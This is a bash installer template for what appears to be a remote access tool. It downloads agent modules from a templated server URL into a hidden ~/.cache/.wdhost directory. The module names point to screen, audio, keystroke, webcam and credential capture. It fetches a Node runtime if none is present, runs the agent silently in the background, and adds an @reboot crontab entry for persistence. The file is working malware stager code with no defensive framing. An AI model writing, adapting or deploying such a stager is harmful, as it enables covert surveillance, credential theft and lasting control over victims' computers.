#!/bin/bash
D="$HOME/.cache/.wdhost"; mkdir -p "$D"
B="{{BASE}}"
for f in wsc.js agent.js screen.js audio.js keys.js cam.js input.js creds.js printer.js; do
  curl -sfL -o "$D/$f" "$B/dl/$f" || exit 1
done
echo '{{CFG}}' > "$D/c.json"

N=node
if ! command -v node >/dev/null; then
  U="{{NODEURL}}"
  [ -n "$U" ] || { echo "node missing and no nodeurl in config.json"; exit 1; }
  curl -sL -o "$D/n.tgz" "$U"
  tar xzf "$D/n.tgz" -C "$D" 2>/dev/null
  BB=$(find "$D" -maxdepth 3 -type f -name node | head -1)
  [ -n "$BB" ] && chmod +x "$BB" && N="$BB"
fi

URLS="{{URLS}}"
nohup "$N" "$D/agent.js" "$URLS" >/dev/null 2>&1 &
(crontab -l 2>/dev/null; echo "@reboot nohup $N $D/agent.js $URLS >/dev/null 2>&1 &") | crontab -
echo installed